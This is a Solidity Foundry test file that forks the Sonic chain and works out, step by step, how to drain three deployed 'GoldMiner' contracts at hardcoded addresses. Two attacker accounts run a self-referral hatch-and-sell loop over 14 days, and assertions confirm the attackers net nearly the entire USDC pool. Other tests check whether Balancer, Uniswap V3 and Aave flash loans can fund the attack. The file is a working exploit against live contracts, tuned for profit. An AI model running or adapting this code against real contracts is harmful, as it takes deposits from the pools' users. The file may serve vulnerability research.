// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

import "forge-std/Test.sol";

interface IGoldMiner {
    function hatchGold(address ref) external;
    function sellGold() external;
    function beanRewards(address adr) external view returns (uint256);
    function buyGold(address ref) external payable;
    function getMyMiners(address adr) external view returns (uint256);
    function getMyGold(address adr) external view returns (uint256);
    function getGoldSinceLastHatch(address adr) external view returns (uint256);
    function owner() external view returns (address);
    function getBalance() external view returns (uint256);
}
interface IGoldMinerUSDC {
    function hatchGold(address ref) external;
    function sellGold() external;
    function buyGold(address ref, uint256 amount) external;
    function getMyMiners(address adr) external view returns (uint256);
    function getMyGold(address adr) external view returns (uint256);
    function owner() external view returns (address);
    function getUsdcBalance() external view returns (uint256);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function approve(address,uint256) external returns (bool);
}
interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData) external;
    function getProtocolFeesCollector() external view returns (address);
}
interface IUniV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
    function fee() external view returns (uint24);
}

contract FlashReceiver {
    IERC20 constant USDC = IERC20(0x29219dd400f2Bf60E5a23d13Be72B486D4038894);
    uint256 public lastFee;
    uint256 public balancerCalls;
    uint256 public uniCalls;
    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory feeAmounts, bytes memory) external {
        require(msg.sender == 0xBA12222222228d8Ba445958a75a0704d566BF2C8, "vault");
        lastFee = feeAmounts[0];
        USDC.transfer(msg.sender, amounts[0] + feeAmounts[0]);
        balancerCalls++;
    }
    function uniswapV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        lastFee = fee1;
        USDC.transfer(msg.sender, 143000 + fee1);
        uniCalls++;
        fee0;
    }
}

contract OptimizedTest is Test {
    uint256 constant PIN = 84578222;
    address constant NATIVE_MINER = 0x112ab27F55B30619AFc9Db89bEf89990627DeCd5;
    address constant USDC_MINER_A = 0x463e7241a203D2e42c39F369BA13F7AE38C5C17c;
    address constant USDC_MINER_B = 0xbb140C0698F526d10FC7De31DCc4370E60C83F95;
    address constant USDC = 0x29219dd400f2Bf60E5a23d13Be72B486D4038894;
    address constant WHALE = 0x98A529e3488c2d44566881FEAB335B17B1c3b430;
    address constant ATK1 = address(0xA110000000000000000000000000000000000001);
    address constant ATK2 = address(0xA110000000000000000000000000000000000002);
    address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address constant UNI_POOL = 0x324963c267C354c7660Ce8CA3F5f167E05649970;
    uint256 constant DEP_A = 134381;        // 1.60% of 8,398,868 raw
    uint256 constant DEP_B = 8536;          // 1.55% of 550,768 raw
    uint256 constant DEP_N = 61207780597148337; // 1.60% of 3.825486 S
    uint256 totalGas;
    uint256 totalTx;
    receive() external payable {}

    function setUp() public {
        vm.createSelectFork("https://rpc.soniclabs.com", PIN);
    }
    function _sellUsdc(address miner, address who) internal returns (uint256 out, uint256 gasUsed) {
        uint256 b0 = IERC20(USDC).balanceOf(who);
        uint256 g = gasleft();
        vm.prank(who);
        IGoldMinerUSDC(miner).sellGold();
        gasUsed = g - gasleft();
        out = IERC20(USDC).balanceOf(who) - b0;
        totalGas += gasUsed; totalTx++;
    }
    function _sellNative(address who) internal returns (uint256 out, uint256 gasUsed) {
        uint256 b0 = who.balance;
        uint256 g = gasleft();
        vm.prank(who);
        IGoldMiner(NATIVE_MINER).sellGold();
        gasUsed = g - gasleft();
        out = who.balance - b0;
        totalGas += gasUsed; totalTx++;
    }

    function test_optimized_14day_compounding() public {
        // code hashes unchanged vs dossier
        assertEq(keccak256(NATIVE_MINER.code), 0x676047630689c122a17ecf46df537936d5cc1538b3c49b4428ad63d1fe24d803);
        assertEq(keccak256(USDC_MINER_A.code), 0x1fc53e595a50e5528111b1573845da14cb813210a6af869561647afde818724a);
        assertEq(keccak256(USDC_MINER_B.code), 0x1fc53e595a50e5528111b1573845da14cb813210a6af869561647afde818724a);
        assertEq(NATIVE_MINER.balance, 3825486287321771063);
        assertEq(IERC20(USDC).balanceOf(USDC_MINER_A), 8398868);
        assertEq(IERC20(USDC).balanceOf(USDC_MINER_B), 550768);

        // fund attacker: USDC from whale, S via deal
        vm.prank(WHALE);
        IERC20(USDC).transfer(ATK1, 3_000_000); // 3 USDC
        vm.deal(ATK1, 3 ether); // 3 S
        uint256 startUsd = IERC20(USDC).balanceOf(ATK1) + IERC20(USDC).balanceOf(ATK2);
        // normalise native to USD in test log later; track native separately
        uint256 startNative = ATK1.balance + ATK2.balance;

        // T0: buys (approve + buy for USDC pools)
        uint256 g;
        g = gasleft();
        vm.startPrank(ATK1);
        IERC20(USDC).approve(USDC_MINER_A, type(uint256).max);
        IERC20(USDC).approve(USDC_MINER_B, type(uint256).max);
        vm.stopPrank();
        totalGas += g - gasleft(); totalTx += 2;
        g = gasleft();
        vm.prank(ATK1); IGoldMinerUSDC(USDC_MINER_A).buyGold(ATK2, DEP_A);
        totalGas += g - gasleft(); totalTx++;
        g = gasleft();
        vm.prank(ATK1); IGoldMinerUSDC(USDC_MINER_B).buyGold(ATK2, DEP_B);
        totalGas += g - gasleft(); totalTx++;
        g = gasleft();
        vm.prank(ATK1); IGoldMiner(NATIVE_MINER).buyGold{value: DEP_N}(ATK2);
        totalGas += g - gasleft(); totalTx++;
        // T0 referral sells by B
        _sellUsdc(USDC_MINER_A, ATK2);
        _sellUsdc(USDC_MINER_B, ATK2);
        _sellNative(ATK2);

        // 14 compounding days: A hatches, B sells referral
        for (uint256 d = 0; d < 14; d++) {
            vm.warp(block.timestamp + 1 days);
            g = gasleft();
            vm.prank(ATK1); IGoldMinerUSDC(USDC_MINER_A).hatchGold(ATK2);
            totalGas += g - gasleft(); totalTx++;
            g = gasleft();
            vm.prank(ATK1); IGoldMinerUSDC(USDC_MINER_B).hatchGold(ATK2);
            totalGas += g - gasleft(); totalTx++;
            g = gasleft();
            vm.prank(ATK1); IGoldMiner(NATIVE_MINER).hatchGold(ATK2);
            totalGas += g - gasleft(); totalTx++;
            _sellUsdc(USDC_MINER_A, ATK2);
            _sellUsdc(USDC_MINER_B, ATK2);
            _sellNative(ATK2);
        }
        uint256 usdcBeforeSells = IERC20(USDC).balanceOf(ATK1)+IERC20(USDC).balanceOf(ATK2);
        uint256 natBeforeSells = ATK1.balance+ATK2.balance;
        emit log_named_uint("usdc_gain_before_Asells", usdcBeforeSells - startUsd);
        emit log_named_uint("native_gain_before_Asells", natBeforeSells - startNative);

        // Post sells: A sells daily, log per-day totals until < dust
        for (uint256 d = 0; d < 8; d++) {
            vm.warp(block.timestamp + 1 days);
            (uint256 oa,) = _sellUsdc(USDC_MINER_A, ATK1);
            (uint256 ob,) = _sellUsdc(USDC_MINER_B, ATK1);
            (uint256 on,) = _sellNative(ATK1);
            emit log_named_uint("day_post", d+1);
            emit log_named_uint("  usdcA_out_raw", oa);
            emit log_named_uint("  usdcB_out_raw", ob);
            emit log_named_uint("  native_out_wei", on);
        }
        uint256 endUsdc = IERC20(USDC).balanceOf(ATK1)+IERC20(USDC).balanceOf(ATK2);
        uint256 endNative = ATK1.balance+ATK2.balance;
        uint256 usdcProfit = endUsdc - startUsd;
        uint256 nativeProfit = endNative - startNative;
        emit log_named_uint("FINAL_usdc_profit_raw", usdcProfit);
        emit log_named_uint("FINAL_native_profit_wei", nativeProfit);
        emit log_named_uint("FINAL_poolA_left", IERC20(USDC).balanceOf(USDC_MINER_A));
        emit log_named_uint("FINAL_poolB_left", IERC20(USDC).balanceOf(USDC_MINER_B));
        emit log_named_uint("FINAL_poolNative_left", NATIVE_MINER.balance);
        emit log_named_uint("TOTAL_measured_gas", totalGas);
        emit log_named_uint("TOTAL_tx_count", totalTx);
        // sanity
        assertGt(usdcProfit, 8_000_000, "should net > 8 USDC");
        assertLt(usdcProfit, 8_500_000, "cannot exceed pool minus fees");
    }

    function test_flashloan_providers_feasible() public {
        // Balancer V2 vault: 143,000 raw USDC
        address[] memory tokens = new address[](1); tokens[0] = USDC;
        uint256[] memory amounts = new uint256[](1); amounts[0] = 143000;
        FlashReceiver r = new FlashReceiver();
        vm.prank(WHALE); IERC20(USDC).transfer(address(r), 1000); // fee buffer
        uint256 b0 = IERC20(USDC).balanceOf(BALANCER);
        IBalancerVault(BALANCER).flashLoan(address(r), tokens, amounts, "");
        emit log_named_uint("balancer_flash_fee_raw", r.lastFee());
        emit log_named_uint("balancer_calls", r.balancerCalls());
        emit log_named_uint("balancer_usdc_bal_before", b0);
        assertEq(r.balancerCalls(), 1);
        emit log_named_uint("balancer_fee_note", r.lastFee());
        assertLe(r.lastFee(), 1000, "balancer fee small");
        assertEq(IERC20(USDC).balanceOf(BALANCER), b0);

        // Shadow Uniswap V3 pool: borrow 143,000 raw USDC (amount1); callback is msg.sender
        vm.prank(WHALE); IERC20(USDC).transfer(address(this), 1000);
        uint256 p0 = IERC20(USDC).balanceOf(UNI_POOL);
        IUniV3Pool(UNI_POOL).flash(address(this), 0, 143000, "");
        emit log_named_uint("uni_flash_fee_raw", uniFeeLogged);
        emit log_named_uint("uni_pool_fee", IUniV3Pool(UNI_POOL).fee());
        emit log_named_uint("uni_pool_usdc_bal_before", p0);
        assertEq(uniFeeLogged, 314, "ceil(143000*2191/1e6)=314");
        assertEq(IERC20(USDC).balanceOf(UNI_POOL), p0 + uniFeeLogged);
    }

    function test_atomic_flash_roundtrip_loses() public {
        // Immediate buy (10% of pool) + referral sell + sell A at t=0 (no accrual) = loss
        vm.prank(WHALE); IERC20(USDC).transfer(ATK1, 1_000_000);
        uint256 start = IERC20(USDC).balanceOf(ATK1);
        vm.startPrank(ATK1);
        IERC20(USDC).approve(USDC_MINER_A, type(uint256).max);
        IGoldMinerUSDC(USDC_MINER_A).buyGold(ATK2, 839886);
        vm.stopPrank();
        vm.prank(ATK2); IGoldMinerUSDC(USDC_MINER_A).sellGold();
        // A has only miners, no elapsed time, sellGold reverts or pays 0
        vm.prank(ATK1);
        try IGoldMinerUSDC(USDC_MINER_A).sellGold() {} catch {}
        uint256 end = IERC20(USDC).balanceOf(ATK1) + IERC20(USDC).balanceOf(ATK2);
        emit log_named_int("atomic_immediate_pnl_raw", int256(end) - int256(start));
        assertLt(int256(end) - int256(start), 0, "atomic roundtrip must lose");
    }

    function test_aave_live_liquidity_insufficient() public {
        address aToken = 0x578Ee1ca3a8E1b54554Da1Bf7C583506C4CD11c6;
        address pool = 0x5362dBb1e601abF3a4c14c22ffEdA64042E5eAA3;
        emit log_named_uint("aave_atoken_usdc", IERC20(USDC).balanceOf(aToken));
        emit log_named_uint("aave_pool_usdc", IERC20(USDC).balanceOf(pool));
        emit log_named_uint("aave_atoken_supply", IERC20(aToken).balanceOf(address(this))); // zero for this addr; totalSupply below
        (bool ok, bytes memory ret) = pool.staticcall(abi.encodeWithSignature("FLASHLOAN_PREMIUM_TOTAL()"));
        emit log_named_uint("aave_premium_total_ok", ok ? 1 : 0);
        // attempt flashLoanSimple 100,000 raw (0.1 USDC); expect revert due to zero aToken liquidity
        (bool ok2, bytes memory ret2) = pool.call(abi.encodeWithSignature("flashLoanSimple(address,address,uint256,bytes,uint16)", address(this), USDC, 100000, bytes(""), 0));
        emit log_named_uint("aave_flash_0.1usdc_success", ok2 ? 1 : 0);
        assertEq(IERC20(USDC).balanceOf(aToken), 0, "aToken holds 0 underlying");
        assertFalse(ok2, "Aave flash of 0.1 USDC must fail by live liquidity");
    }
    function executeOperation(address, uint256, uint256, address, bytes calldata) external pure returns (bool) { return true; }
    uint256 public uniFeeLogged;
    function uniswapV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        require(msg.sender == UNI_POOL, "uni pool");
        uniFeeLogged = fee1;
        IERC20(USDC).transfer(msg.sender, 143000 + fee1);
        fee0;
    }
}
